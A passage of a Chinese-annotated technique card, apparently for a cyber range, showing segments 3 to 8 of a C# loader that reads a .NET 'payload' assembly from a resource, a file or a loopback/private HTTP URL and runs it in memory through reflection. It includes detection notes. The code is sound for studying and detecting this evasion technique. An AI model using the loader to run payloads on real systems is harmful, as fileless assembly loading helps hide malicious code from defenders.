                    ", sha256[0:8]=" + Sha256Prefix(imageBytes), null, remoteAddr, imageBytes.Length, ElapsedMs(t0));
                try { return InvokeEntry(asm, cfg); }   // finally 注销回调、释放流并清空字节缓冲
                // 入口调用与参数构造集中在此；被调方法异常在 LogAndExit 中解包 TargetInvocationException。
                catch (Exception ex)
                { return LogAndExit("entry.failed", "entry invocation failed", ex, remoteAddr, null, null); }
            }
            // 未被内部分支捕获的异常写 loader.failed 并按类型映射退出码。
            catch (Exception ex)
            { return LogAndExit("loader.failed", "unhandled loader error", ex, null, null, null); }
            // finally 保证无论成功、失败还是 --selftest 返回，都释放解析回调与资源索引。
            finally
            {
                // 用注册时保存的同一委托实例 -= 注销，避免回调闭包长期驻留。
                UnregisterResolveHandler();
                // 清空资源别名字典并解除引用，供 GC 回收。
                if (_resourceIndex != null) { _resourceIndex.Clear(); _resourceIndex = null; }
            }
        }
```
条件：见卡头前提；本段另需配置阶段给出的 `<SOURCE>` 对应资源、文件或回环服务可用；入口调用仅发生在非 `--selftest` 分支。
检测/噪声：`Assembly.Load(byte[])` 进入 CLR Loader 路径，产生 `Microsoft-Windows-DotNETRuntime` 的程序集/模块加载与 JIT 事件，无指向该程序集的 Sysmon 7 映像；HTTP 分支另见 Sysmon 3 网络连接，日志事件由 stderr 输出。

### 3. BuildMacroDefaults 编译期默认宏表

`BuildMacroDefaults` 把 11 个可选的 `CSKF_*_DEFAULT` 编译宏收集为序数键字典，键名与 JSON 字段一致，作为四层合并的最底层回退。输入与输出均为编译期常量集合；未定义的宏不会入表，由 `FirstNonEmpty` 退回内置靶场默认，不存在失败分支。

```csharp
// DotNet反射加载器.cs 第 3/15 段：BuildMacroDefaults 编译期默认宏表
        // ---------------------- 配置：四层合并与校验（D02 3.1/3.2） ----------------------
        // BuildMacroDefaults：把编译期 CSKF_*_DEFAULT 宏收集为最低优先级配置层。
        // 无入参，返回以 JSON 字段名为键的字典；未定义的宏不写入，由 FirstNonEmpty 退回内置靶场默认。
        // 无失败分支；宏值须为 C# 字符串字面量，编译错误由构建阶段发现。
        private static Dictionary<string, string> BuildMacroDefaults()
        {
            // 使用序数键比较，避免不同区域设置下字段名大小写折叠造成冲突。
            Dictionary<string, string> d = new Dictionary<string, string>(StringComparer.Ordinal);
// CSKF_CONFIG_DEFAULT：显式配置文件入口的编译期兜底路径。
#if CSKF_CONFIG_DEFAULT
            d["config_file"] = CSKF_CONFIG_DEFAULT;
#endif
// CSKF_LOG_LEVEL_DEFAULT：<LOG_LEVEL> 的编译期兜底值。
#if CSKF_LOG_LEVEL_DEFAULT
            d["log_level"] = CSKF_LOG_LEVEL_DEFAULT;
#endif
// CSKF_LOG_FILE_DEFAULT：<LOG_FILE> 的编译期兜底值。
#if CSKF_LOG_FILE_DEFAULT
            d["log_file"] = CSKF_LOG_FILE_DEFAULT;
#endif
// CSKF_SOURCE_DEFAULT：<SOURCE> 的编译期兜底值。
#if CSKF_SOURCE_DEFAULT
            d["source"] = CSKF_SOURCE_DEFAULT;
#endif
// CSKF_RESOURCE_NAME_DEFAULT：<RESOURCE_NAME> 的编译期兜底值。
#if CSKF_RESOURCE_NAME_DEFAULT
            d["resource_name"] = CSKF_RESOURCE_NAME_DEFAULT;
#endif
// CSKF_PAYLOAD_DEFAULT：<PAYLOAD_PE> 的编译期兜底值。
#if CSKF_PAYLOAD_DEFAULT
            d["payload_pe"] = CSKF_PAYLOAD_DEFAULT;
#endif
// CSKF_ASSEMBLY_URL_DEFAULT：<ASSEMBLY_URL> 的编译期兜底值。
#if CSKF_ASSEMBLY_URL_DEFAULT
            d["assembly_url"] = CSKF_ASSEMBLY_URL_DEFAULT;
#endif
// CSKF_ENTRY_TYPE_DEFAULT：<ENTRY_TYPE> 的编译期兜底值。
#if CSKF_ENTRY_TYPE_DEFAULT
            d["entry_type"] = CSKF_ENTRY_TYPE_DEFAULT;
#endif
// CSKF_ENTRY_METHOD_DEFAULT：<ENTRY_METHOD> 的编译期兜底值。
#if CSKF_ENTRY_METHOD_DEFAULT
            d["entry_method"] = CSKF_ENTRY_METHOD_DEFAULT;
#endif
// CSKF_ENTRY_ARGS_DEFAULT：<ENTRY_ARGS> 的编译期兜底值。
#if CSKF_ENTRY_ARGS_DEFAULT
            d["entry_args"] = CSKF_ENTRY_ARGS_DEFAULT;
#endif
// CSKF_MODE_DEFAULT：<MODE> 的编译期兜底值。
#if CSKF_MODE_DEFAULT
            d["mode"] = CSKF_MODE_DEFAULT;
#endif
            // 返回仅含已定义宏的字典；调用方按优先级在其后追加更高层取值。
            return d;
        }
```
条件：见卡头前提；本段另需编译时通过 `/define:CSKF_<NAME>_DEFAULT` 提供字符串字面量宏值，未定义时使用内置占位符默认值。
检测/噪声：无独立行为，随主流程（Main 入口与主流程编排）触发；仅在字段初始化时构造内存字典，不产生文件或进程事件。

### 4. TryLoadConfig 四层配置合并与最终校验

`TryLoadConfig` 把命令行、`CSKF_*` 环境变量、JSON 文件与编译宏按优先级合并到 `Config`，并统一校验枚举、路径长度、`..` 穿越、回环/私网 URL 与必填入口字段。输入为 `args` 与输出 `cfg`/`err`，返回 `true` 表示配置可用；未知或缺值参数、非法枚举/URL/路径、显式配置文件缺失返回 `false`（退出 1），JSON 语法与读取错误分别归 `E_JSON`/`E_PERM`。

```csharp
// DotNet反射加载器.cs 第 4/15 段：TryLoadConfig 四层配置合并与最终校验
        // TryLoadConfig：按「命令行 > CSKF_* 环境变量 > JSON 字段 > 编译宏/内置默认」合并配置并统一校验。
        // 输入 args 与待填充 cfg，输出 err；返回 true 表示配置可用，false 时 err 带 E_ARG/E_NOT_FOUND/E_JSON/E_PERM 短码。
        // 失败分支：参数或枚举/路径/URL 非法、显式配置缺失返回 1，JSON 语法错误返回 3，配置文件读取被拒返回 4；--help 跳过业务校验。
        private static bool TryLoadConfig(string[] args, Config cfg, out string err)
        {
            // 先清空错误缓冲，确保各失败路径写入本轮原因。
            err = "";
            // 命令行键值表作为最高优先级层，供后续合并与显式配置判断使用。
            Dictionary<string, string> cli = new Dictionary<string, string>(StringComparer.Ordinal);
            // 参数解析失败直接返回，不读取配置文件与环境变量。
            if (!TryParseCli(args, cli, cfg, out err)) return false;
            // --help 只需选项已解析，跳过配置文件与业务字段校验。
            if (cfg.Help) return true;

            // 层 1/4：配置文件入口 --config > CSKF_CONFIG > 编译宏 > ./cskf.json
            // 显式入口标志：--config 或非空 CSKF_CONFIG 均视为显式指定，文件缺失即失败。
            bool explicitConfig = cli.ContainsKey("config_file") ||
                !string.IsNullOrEmpty(Environment.GetEnvironmentVariable("CSKF_CONFIG"));
            // 按 --config > CSKF_CONFIG > 编译宏 > ./cskf.json 选取配置文件路径。
            string configPath = cli.ContainsKey("config_file") ? cli["config_file"] :
                FirstNonEmpty(Environment.GetEnvironmentVariable("CSKF_CONFIG"), MacroValue("config_file"), "./cskf.json");
            // 拒绝大于 260 字符或含 .. 段的配置路径，防止越出工作目录，归 E_ARG。
            if (configPath.Length > 260 || HasParentTraversal(configPath)) { err = "E_ARG: invalid --config path"; return false; }

            // 层 3：JSON 文件。显式指定但不存在报 E_ARG；默认路径不存在时跳过文件层。
            // 保存 JSON 顶层扁平字段，用于合并与未知字段告警。
            Dictionary<string, string> json = new Dictionary<string, string>(StringComparer.Ordinal);
            // 仅当配置文件存在时才读取，允许无配置文件的纯命令行/环境变量运行。
            if (File.Exists(configPath))
            {
                // raw 保留原始字节供严格 UTF-8 与 BOM 校验；parseErr 接收语法原因。
                byte[] raw; string parseErr;
                // 按二进制读取全部字节，避免文本模式转换破坏 UTF-8 与 BOM 判定。
                try { raw = File.ReadAllBytes(configPath); }
                // 读取失败（含权限拒绝）归 E_PERM(4)，原异常类型仅用于日志文本。
                catch (Exception ex) { err = "E_PERM: cannot read config (" + ex.GetType().Name + ")"; return false; }
                // BOM、非法 UTF-8、语法错误或重复键统一加 E_JSON 前缀，由 Main 退出 3。
                if (!TryParseFlatJson(raw, json, out parseErr)) { err = "E_JSON: " + parseErr; return false; }
            }
            // 显式指定却不存在的配置文件归 E_NOT_FOUND(1)，不静默回退默认路径。
            else if (explicitConfig) { err = "E_NOT_FOUND: explicit --config does not exist"; return false; }

            // 层 2：CSKF_<FIELD_UPPER> 环境变量非空时覆盖 JSON；层 4：编译宏/内置默认最终回退。
            // 十个可合并字段白名单，与配置表 JSON 列名一一对应。
            string[] fields = new string[] { "log_level", "log_file", "source", "resource_name",
                "payload_pe", "assembly_url", "entry_type", "entry_method", "entry_args", "mode" };
            // 保存每个字段的最终取值，避免直接多次改写 cfg。
            Dictionary<string, string> merged = new Dictionary<string, string>(StringComparer.Ordinal);
            // 逐字段执行四层优先级合并。
            for (int i = 0; i < fields.Length; i++)
            {
                // key 为当前合并字段名。
                string key = fields[i];
                // FirstNonEmpty 返回首个非空值；空串按未设置处理，使低层值可继续生效。
                merged[key] = FirstNonEmpty(cli.ContainsKey(key) ? cli[key] : null,
                    Environment.GetEnvironmentVariable("CSKF_" + key.ToUpperInvariant()),
                    json.ContainsKey(key) ? json[key] : null, MacroValue(key));
            }
            // 遍历 JSON 键，只做一次未知字段计数告警。
            foreach (string k in json.Keys)
                // 只输出告警次数，绝不打印未知字段名与值，避免泄露配置原文。
                if (!merged.ContainsKey(k))
                { Log("WARN", "config.unknown_field", 0, "ignoring unknown config field", null, null, null, null); break; }
            // 写入日志级别与可选日志文件路径。
            cfg.LogLevel = GetOr(merged, "log_level", "INFO"); cfg.LogFile = GetOr(merged, "log_file", "");
            // 写入输入来源枚举与嵌入资源全名。
            cfg.Source = GetOr(merged, "source", "resource"); cfg.ResourceName = GetOr(merged, "resource_name", "CSKF.Embedded.Assembly");
            // 写入本地托管 PE 路径与回环 HTTP URL。
            cfg.PayloadPe = GetOr(merged, "payload_pe", "./payload/demo.exe"); cfg.AssemblyUrl = GetOr(merged, "assembly_url", "");
            // 写入入口类型全名与方法名。
            cfg.EntryType = GetOr(merged, "entry_type", ""); cfg.EntryMethod = GetOr(merged, "entry_method", "");
            // 写入靶场入口参数与调用模式枚举。
            cfg.EntryArgs = GetOr(merged, "entry_args", ""); cfg.Mode = GetOr(merged, "mode", "entrypoint");

            // 最终校验：枚举、路径、URL 与必填项；失败归 E_ARG/E_NOT_FOUND（退出码 1）。
            // 先校验三个枚举值落在允许集合内。
            bool ok = IsOneOf(cfg.LogLevel, "DEBUG", "INFO", "WARN", "ERROR") &&
                IsOneOf(cfg.Source, "resource", "file", "http") &&
                IsOneOf(cfg.Mode, "entrypoint", "instance") &&
                // 日志文件与载荷路径均限制 ≤260 字符且不含 .. 段。
                cfg.LogFile.Length <= 260 && !HasParentTraversal(cfg.LogFile) &&
                // 载荷路径同样禁止父目录穿越，仅允许工作目录内的自备测试文件。
                cfg.PayloadPe.Length <= 260 && !HasParentTraversal(cfg.PayloadPe) &&
                // 资源名限制长度并拒绝 NUL，防止资源查找异常或未定义行为。
                cfg.ResourceName.Length <= 260 && cfg.ResourceName.IndexOf('\0') < 0 &&
                // --source http 必须通过 IsLabHttpUrl 的回环/私网白名单。
                (cfg.Source != "http" || IsLabHttpUrl(cfg.AssemblyUrl)) &&
                // --mode instance 必须显式给出入口类型与方法名，否则无法确定目标。
                (cfg.Mode != "instance" || (cfg.EntryType.Length > 0 && cfg.EntryMethod.Length > 0)) &&
                // 限制类型/方法/参数长度，防止超长日志与拼接异常。
                cfg.EntryType.Length <= 512 && cfg.EntryMethod.Length <= 256 && cfg.EntryArgs.Length <= 8192;
            // 合并或校验不通过时返回 E_ARG，由 Main 写 config.invalid 并退出 1。
            if (!ok) { err = "E_ARG: invalid enum, path, lab URL or required entry field"; return false; }
            // 全部校验通过，Config 可供后续加载流程使用。
            return true;
        }
```
条件：见卡头前提；本段另需 `<CONFIG_FILE>` 按 `--config > CSKF_CONFIG > 宏 > ./cskf.json` 解析，默认路径可不存在，显式路径必须可读。
检测/噪声：读取配置文件属于本机文件访问；未知字段只记一次 `config.unknown_field` WARN 且不打印字段名与值，不创建进程或网络连接。

### 5. 命令行参数与扁平严格 JSON 解析

`TryParseCli` 扫描带值与开关选项并拒绝未知、缺值或重复参数；`TryParseFlatJson` 以正则子集解析扁平 JSON 对象，拒绝 BOM、非法 UTF-8、顶层非对象、尾随逗号、重复键与非法转义。输入为命令行数组或配置原始字节，输出分别为 `cli`/`cfg` 与字段字典；语法类失败归 `E_ARG`（退出 1）或 `E_JSON`（退出 3），不执行任何加载动作。

```csharp
// DotNet反射加载器.cs 第 5/15 段：命令行参数与扁平严格 JSON 解析
        // TryParseCli：解析 `--selftest`/`--help`/`-h` 与全部带值选项。
        // 输入 args，输出 cli 字典与 cfg 开关、err；返回 true 表示参数合法，未知、缺值或重复选项返回 false 并记 E_ARG。
        // 重复选项直接拒绝以避免优先级歧义；选项值文本在错误信息中截断到 64 字符。
        private static bool TryParseCli(string[] args, Dictionary<string, string> cli, Config cfg, out string err)
        {
            // 清空错误缓冲，避免沿用上一次失败文本。
            err = "";
            // 带值选项表，去掉前导 `--` 并把 `-` 换成 `_` 后即 JSON 字段名。
            string[] valued = new string[] { "--config", "--log-level", "--log-file", "--source",
                "--resource-name", "--payload-file", "--assembly-url", "--entry-type",
                "--entry-method", "--entry-args", "--mode" };
            // 从第一个参数开始单遍扫描；消费带值选项后由 ++i 跳过其值。
            for (int i = 0; i < args.Length; i++)
            {
                // a 为当前参数，key 为匹配到的规范化字段名。
                string a = args[i], key = null;
                // --selftest 置位离线校验开关，无需参数值。
                if (a == "--selftest") { cfg.Selftest = true; continue; }
                // --help/-h 置位帮助开关，由 Main 打印用法退出 0。
                if (a == "--help" || a == "-h") { cfg.Help = true; continue; }
                // 在带值选项表中查找当前参数。
                for (int j = 0; j < valued.Length; j++)
                    // 命中后转换为下划线字段名并结束查找。
                    if (a == valued[j]) { key = valued[j].Substring(2).Replace('-', '_'); break; }
                // 拒绝未知选项、位于末尾的缺值选项以及重复出现的选项。
                if (key == null || i + 1 >= args.Length || cli.ContainsKey(key))
                // 错误信息中的原参数截断到 64 字符，避免超长或换行污染日志。
                { err = "E_ARG: unknown, missing or duplicated option " + TrimForLog(a, 64); return false; }
                // 消费下一个参数作为选项值并写入 cli 字典。
                cli[key] = args[++i];
            }
            // 全部参数合法。
            return true;
        }

        // 扁平 JSON 对象子集：拒绝 BOM、非法 UTF-8、重复键、顶层非对象、嵌套字段与尾随逗号。
        // 用 Regex.Unescape 处理 JSON 字符串转义；不依赖 System.Text.Json，兼容 .NET Framework 4.8。
        // TryParseFlatJson：以最小严格子集解析 UTF-8 无 BOM 扁平 JSON 对象。
        // 输入 raw 字节，输出 result 字典与 err；返回 true 表示解析成功且无重复键。
        // 失败分支：BOM、非法 UTF-8、顶层非对象、尾随逗号、语法错误、非法转义或重复键均写入原因并返回 false，由调用方归 E_JSON(3)；用 Regex.Unescape 兼容 .NET Framework 4.8。
        private static bool TryParseFlatJson(byte[] raw, Dictionary<string, string> result, out string err)
        {
            // 清空错误文本供逐项检查写入。
            err = "";
            // 显式拒绝 UTF-8 BOM（EF BB BF），与 D02 配置约定一致。
            if (raw.Length >= 3 && raw[0] == 0xEF && raw[1] == 0xBB && raw[2] == 0xBF)
            { err = "UTF-8 BOM is not allowed"; return false; }
            // text 保存严格解码后的 JSON 文本。
            string text;
            // 用抛异常的 UTF8Encoding 解码，拒绝非法字节序列与过长编码。
            try { text = new UTF8Encoding(false, true).GetString(raw); }
            // 捕获解码回退异常并转为可读原因，供调用方加 E_JSON 前缀。
            catch (DecoderFallbackException) { err = "invalid UTF-8"; return false; }
            // 去掉对象外围空白，容许格式化缩进。
            text = text.Trim();
            // 顶层必须是带花括号的 JSON 对象，标量或数组一律拒绝。
            if (text.Length < 2 || text[0] != '{' || text[text.Length - 1] != '}')
            { err = "top-level value is not an object"; return false; }
            // 剥去最外层花括号后按「键: 值」对逐段扫描。
            string body = text.Substring(1, text.Length - 2).Trim();
            // 空对象 {} 无字段，直接合法返回。
            if (body.Length == 0) return true;
            // 结尾逗号属于 JSON 语法错误，单独拦截以给出明确原因。
            if (body.EndsWith(",")) { err = "trailing comma"; return false; }
            // 正则以 \G 锚定上一匹配末尾；仅接受双引号键与字符串/布尔/null/数字标量，不解析嵌套对象或数组。
            Regex pair = new Regex(@"\G""((?:[^""\\]|\\.)*)""\s*:\s*(""(?:[^""\\]|\\.)*""|true|false|null|-?[0-9]+(?:\.[0-9]+)?(?:[eE][+-]?[0-9]+)?)\s*(?:,|$)", RegexOptions.CultureInvariant);
            // pos 为当前扫描偏移。
            int pos = 0;
            // 逐对匹配直到 body 末尾；任一步失配即语法错误。
            while (pos < body.Length)
            {
                // 从 pos 处尝试匹配一个完整的键值对。
                Match m = pair.Match(body, pos);
                // 首个不匹配位置即为语法错误偏移，便于定位配置问题。
                if (!m.Success) { err = "syntax error near offset " + pos; return false; }
                // key 与 val 保存解码后的文本。
                string key, val;
                // 对键和带引号的值做转义解码；非字符串标量原样返回文本。
                try { key = UnescapeJsonLiteral(m.Groups[1].Value); val = UnescapeJsonLiteral(m.Groups[2].Value); }
                // Regex.Unescape 遇到非法转义会抛 ArgumentException，统一归为转义错误。
                catch (ArgumentException) { err = "invalid escape sequence"; return false; }
                // 重复键按 D02 拒绝，避免同名配置项产生优先级歧义。
                if (result.ContainsKey(key)) { err = "duplicate key"; return false; }
                // 写入扁平字段表。
                result[key] = val;
                // 前移到本对末尾继续扫描下一对。
                pos = m.Index + m.Length;
            }
            // 所有键值对合法且无重复。
            return true;
        }
```
条件：见卡头前提；本段另需 JSON 顶层为 UTF-8 无 BOM 的扁平字符串/标量对象，不支持嵌套对象或数组作为字段值。
检测/噪声：无独立行为，随主流程（TryLoadConfig 四层配置合并与最终校验）触发；纯内存解析，不产生文件或进程事件。

### 6. 路径、URL、枚举与合并辅助函数

本段提供 JSON 字面量反转义、父目录穿越检测、回环/私网 URL 白名单以及字典取值与枚举判定辅助函数，供配置合并与日志脱敏复用。输入为字符串或字典，输出为布尔值或选取后的字符串；URL 护栏拒绝 `user:pass@`、query、fragment 与外部主机，路径护栏拒绝任何 `..` 段，失败只体现为 `false` 或 `null`。

```csharp
// DotNet反射加载器.cs 第 6/15 段：路径、URL、枚举与合并辅助函数
        // UnescapeJsonLiteral：解码 JSON 字符串字面量转义，供 TryParseFlatJson 复用。
        // 输入 lit（可能带外层双引号或为非字符串标量文本），返回解码字符串；非法转义抛 ArgumentException 由调用方归 E_JSON。
        private static string UnescapeJsonLiteral(string lit)
        // 仅当首尾均为双引号时剥去外层引号，数字/布尔/null 文本保持原样。
        { bool q = lit.Length >= 2 && lit[0] == '"' && lit[lit.Length - 1] == '"';
          // Regex.Unescape 处理 \"、\\、\n、\uXXXX 等标准 JSON 转义。
          return Regex.Unescape(q ? lit.Substring(1, lit.Length - 2) : lit); }
        // HasParentTraversal：检测路径分段中是否含 `..`，防止相对路径越出工作目录。
        // 输入路径字符串，返回 true 表示存在父目录穿越段；不访问文件系统。
        private static bool HasParentTraversal(string p)
        // 统一把反斜杠换成正斜杠再切分，覆盖 Windows 与 POSIX 分隔符。
        { string[] parts = p.Replace('\\', '/').Split(new char[] { '/' });
          // 任一分段等于 `..` 即判为越界路径。
          for (int i = 0; i < parts.Length; i++) if (parts[i] == "..") return true; return false; }

        // 只放行回环与私网目标，防止默认值或误用指向真实外部主机；不含 userinfo/query/fragment。
        // IsLabHttpUrl：校验 <ASSEMBLY_URL> 仅指向回环或私网 http(s) 资源。
        // 输入 url，返回 true 表示通過白名单；空串、超 512 字符、非绝对 URI、非 http(s)、含凭据/query/fragment 或外部主机均返回 false。
        private static bool IsLabHttpUrl(string url)
        {
            // uri 接收 Uri.TryCreate 的解析结果。
            Uri uri;
            // 一次性拒绝空值、超长、非绝对 URI、非 http(s) 协议与含 userinfo/query/fragment 的 URL。
            if (string.IsNullOrEmpty(url) || url.Length > 512 || !Uri.TryCreate(url, UriKind.Absolute, out uri) ||
                (uri.Scheme != Uri.UriSchemeHttp && uri.Scheme != Uri.UriSchemeHttps) ||
                !string.IsNullOrEmpty(uri.UserInfo) || !string.IsNullOrEmpty(uri.Query) ||
                !string.IsNullOrEmpty(uri.Fragment)) return false;
            // 主机名转小写比较，避免大小写变形绕过白名单。
            string h = uri.Host.ToLowerInvariant();
            // 放行 localhost、IPv6 回环 ::1 以及 127/8、10/8、192.168/16 私有网段。
            if (h == "localhost" || h == "::1" || h.StartsWith("127.") || h.StartsWith("10.") ||
                h.StartsWith("192.168.")) return true;
            // 拆出点分四段，用于判定 172.16.0.0/12 私网段。
            string[] seg = h.Split(new char[] { '.' }); int n;
            // 第二段落在 16..31 且总段数为 4 才视为私网，其余主机拒绝。
            return h.StartsWith("172.") && seg.Length == 4 && int.TryParse(seg[1], out n) && n >= 16 && n <= 31;
        }

        // MacroValue：从编译宏字典取字段名对应值，缺失返回 null。
        private static string MacroValue(string key)
        // 字典已按序数键建立，直接 TryGetValue 避免抛 KeyNotFoundException。
        { string v; return MacroDefaults.TryGetValue(key, out v) ? v : null; }
        // GetOr：字典取值失败时返回调用方指定的回退值。
        private static string GetOr(Dictionary<string, string> d, string key, string fallback)
        // 仅做一次 TryGetValue，不修改字典。
        { string v; return d.TryGetValue(key, out v) ? v : fallback; }
        // FirstNonEmpty：按参数顺序返回首个非 null 且非空字符串，实现层优先级覆盖。
        private static string FirstNonEmpty(params string[] c)
        // 全为空则返回 null，让下一层继续生效。
        { for (int i = 0; i < c.Length; i++) if (!string.IsNullOrEmpty(c[i])) return c[i]; return null; }
        // IsOneOf：判定字符串是否精确等于允许集合中的某一项，用于枚举校验。
        private static bool IsOneOf(string v, params string[] allowed)
        // 逐项做序数相等比较，未命中返回 false。
        { for (int i = 0; i < allowed.Length; i++) if (v == allowed[i]) return true; return false; }
```
条件：见卡头前提；本段另需按 `Regex.Unescape` 解码 JSON 转义，URL 仅允许 `localhost`、`::1`、`127.0.0.0/8`、`10.0.0.0/8`、`192.168.0.0/16` 与 `172.16.0.0/12`。
检测/噪声：无独立行为，随主流程（TryLoadConfig 四层配置合并与最终校验）触发；纯字符串计算，不产生系统遥测。

### 7. ReadAssemblyBytes 与 ReadStreamCapped 字节读取

`ReadAssemblyBytes` 按 `<SOURCE>` 从嵌入资源、本地文件或回环 HTTP 取程序集字节，并回传脱敏后的 `remoteAddr`；`ReadStreamCapped` 以 80 KiB 块流式读取并用 64 MiB 上限逐块校验。输入为 `Config` 与任意流，输出为非空 `byte[]`；资源/文件缺失抛 `FileNotFoundException`（1），空字节或超限抛 `InvalidDataException`（3），成功只记长度与 SHA-256 前 8 位。

```csharp
// DotNet反射加载器.cs 第 7/15 段：ReadAssemblyBytes 与 ReadStreamCapped 字节读取
        // ---------------------- 输入来源：资源 / 文件 / 回环 HTTP ----------------------
        // ReadAssemblyBytes：按 <SOURCE> 分派读取完整程序集字节，并回传脱敏远程地址。
        // 输入 Config，输出 out remoteAddr（仅 HTTP 分支为 IP:端口）与 byte[]；同时记录 bytes.read 与 DEBUG 级 bytes.digest。
        // 失败分支：资源/文件缺失抛 FileNotFoundException(1)，空字节或超 64 MiB 抛 InvalidDataException(3)，HTTP 网络异常由 FetchHttp 抛出(2)，均由 Main 统一映射。
        private static byte[] ReadAssemblyBytes(Config cfg, out string remoteAddr)
        {
            // 默认无远程地址，仅 HTTP 分支写入 IP:端口。
            remoteAddr = "";
            // 计时起点供 bytes.read 的 duration_ms 使用。
            long t0 = NowTicks();
            // data 保存三条来源分支共用的程序集字节。
            byte[] data;
            // 嵌入资源分支：字节随加载器一起编译，不需要额外磁盘文件。
            if (cfg.Source == "resource")
            {
                // 资源需在构建时以 /resource: 或 <EmbeddedResource> 附加自备无害程序集。
                // 以当前执行程序集为清单来源，避免依赖外部路径。
                Assembly self = Assembly.GetExecutingAssembly();
                // 按 <RESOURCE_NAME> 打开只读流，using 保证异常路径也关闭。
                using (Stream s = self.GetManifestResourceStream(cfg.ResourceName))
                {
                    // 资源名不匹配时列出可用资源名（截断到 200 字符）并抛 E_NOT_FOUND。
                    if (s == null)
                    // resource.missing 事件同时记录 E_NOT_FOUND 短码与耗时。
                    { Log("ERROR", "resource.missing", 1,
                        "embedded resource not found; available=" + TrimForLog(string.Join(",", self.GetManifestResourceNames()), 200),
                        "E_NOT_FOUND: resource_name not matched", null, null, ElapsedMs(t0));
                      // 抛出的 FileNotFoundException 由 Main 映射为退出码 1。
                      throw new FileNotFoundException("E_NOT_FOUND: embedded resource not found"); }
                    // 统一走 64 MiB 上限的流式读取，防止单分支遗漏长度校验。
                    data = ReadStreamCapped(s);
                }
            }
            // 本地文件分支：只读自备无害托管 PE，不写回、不移动。
            else if (cfg.Source == "file")
            {
                // 只读自备无害托管 PE；先查长度避免读入超限文件，不写回、不移动。
                // 先取 FileInfo 做存在性与长度预检，避免直接打开不存在或超大文件。
                FileInfo fi = new FileInfo(cfg.PayloadPe);
                // 文件缺失记 file.missing 并抛 E_NOT_FOUND，映射退出码 1。
                if (!fi.Exists)
                { Log("ERROR", "file.missing", 1, "payload file not found", "E_NOT_FOUND: payload_pe", null, null, ElapsedMs(t0));
                  throw new FileNotFoundException("E_NOT_FOUND: payload_pe not found"); }
                // 空文件或超过 64 MiB 记 file.size 并抛 E_VERIFY，映射退出码 3。
                if (fi.Length <= 0 || fi.Length > MaxAssemblyBytes)
                { Log("ERROR", "file.size", 3, "payload size out of range", "E_VERIFY: 1 B - 64 MiB", null, null, ElapsedMs(t0));
                  throw new InvalidDataException("E_VERIFY: payload size out of range"); }
                // 只读共享方式打开后用统一流式上限读取；using 关闭 FileStream。
                using (FileStream fs = new FileStream(cfg.PayloadPe, FileMode.Open, FileAccess.Read, FileShare.Read)) data = ReadStreamCapped(fs);
            }
            // HTTP 分支由 FetchHttp 取字节并回填 remoteAddr。
            else data = FetchHttp(cfg, out remoteAddr);

            // 记录来源、字节数、耗时与脱敏远程地址，供调用链对齐。
            Log("INFO", "bytes.read", 0, "assembly bytes read from " + cfg.Source,
                null, remoteAddr, data.Length, ElapsedMs(t0));
            // 脱敏：只记长度与 SHA-256 前 8 位十六进制，绝不打印程序集内容或完整 URL。
            // 摘要前缀仅在 DEBUG 级别输出，避免常规日志暴露任何内容指纹之外的信息。
            Log("DEBUG", "bytes.digest", 0, "sha256[0:8]=" + Sha256Prefix(data),
                null, remoteAddr, data.Length, null);
            // 返回已校验长度的非空程序集字节数组。
            return data;
        }

        // ReadStreamCapped：以 80 KiB 块把任意流读入内存，并逐块执行 64 MiB 上限校验。
        // 输入 Stream，输出非空 byte[]；累计字节为 0 或超过 MaxAssemblyBytes 时抛 InvalidDataException（E_VERIFY，退出 3）。
        // 失败时不会返回部分缓冲，using 确保 MemoryStream 释放。
        private static byte[] ReadStreamCapped(Stream s)
        {
            // 临时内存缓冲累积各块，using 保证异常路径也释放。
            using (MemoryStream ms = new MemoryStream())
            {
                // 80 KiB 读取块与 HttpClient 分块策略一致，累计 total 用于逐块上限判断。
                byte[] buf = new byte[81920]; long total = 0; int n;
                // 循环读取直到流末尾（Read 返回 0）。
                while ((n = s.Read(buf, 0, buf.Length)) > 0)
                // 先累加本块字节数再判定上限。
                { total += n;
                  // 任一块使累计值超过 64 MiB 即拒绝，避免无界内存放大。
                  if (total > MaxAssemblyBytes) throw new InvalidDataException("E_VERIFY: assembly exceeds 64 MiB");
                  // 仅在上限检查通过后才把本块写入 MemoryStream。
                  ms.Write(buf, 0, n); }
                // 空流不产生有效程序集，按 E_VERIFY 拒绝。
                if (total <= 0) throw new InvalidDataException("E_VERIFY: empty assembly bytes");
                // 返回完整字节数组。
                return ms.ToArray();
            }
        }
```
条件：见卡头前提；资源分支需在构建时附加 `/resource:` 或 `<EmbeddedResource>`，文件分支需 `<PAYLOAD_PE>` 存在且 ≤64 MiB，HTTP 分支需 `<ASSEMBLY_URL>` 可达。
检测/噪声：`--source file` 产生本地文件读取审计；`--source http` 产生回环 TCP/HTTP 连接（Sysmon 3）且响应体可见 `MZ`/`PE` 头；`bytes.read`/`bytes.digest` 只记字节数与摘要前缀，不打印程序集内容。

### 8. FetchHttp 回环 HTTP 取字节双分支

`FetchHttp` 解析已校验的 `<ASSEMBLY_URL>`，构造 `IP:端口` 形式的 `remoteAddr`，并按编译开关选择 `WebClient.DownloadData`（对照上游调用链）或 `HttpClient` + `ResponseHeadersRead` 流式读取。输入为 `Config`，输出为程序集字节与远程地址；非 2xx、连接失败或超时由调用方归 2，空响应或超 64 MiB 归 3。

```csharp
// DotNet反射加载器.cs 第 8/15 段：FetchHttp 回环 HTTP 取字节双分支
        // FetchHttp：从已校验的回环/私网 URL 获取程序集字节并输出脱敏地址。
        // 输入 Config，输出 out remoteAddr（IP:端口）与 byte[]；.NET Framework 4.8 或 CSKF_LEGACY_WEBCLIENT 用 WebClient.DownloadData 对照上游链，.NET 6+ 默认用 HttpClient 流式读取。
        // 失败分支：WebException/HttpRequestException/TimeoutException 记 http.fetch.failed 后抛出并归退出码 2；空响应、声明长度或实际字节越界归 E_VERIFY(3)。
        private static byte[] FetchHttp(Config cfg, out string remoteAddr)
        {
            // URL 已由 TryLoadConfig 的 IsLabHttpUrl 验证为回环/私网绝对地址。
            Uri uri = new Uri(cfg.AssemblyUrl);
            // 未显式指定端口时按协议补 443 或 80，保证 remote_addr 完整。
            int port = uri.Port > 0 ? uri.Port : (uri.Scheme == Uri.UriSchemeHttps ? 443 : 80);
            // 日志只保留 IP:端口，不记录路径、查询串与凭据。
            remoteAddr = uri.Host + ":" + port.ToString(CultureInfo.InvariantCulture);
            // 计时起点供 http.fetch.failed 的 duration_ms 使用。
            long t0 = NowTicks();
// 条件编译：CSKF_NETFX 或显式旧客户端宏时走 WebClient 对照分支。
#if CSKF_NETFX || CSKF_LEGACY_WEBCLIENT
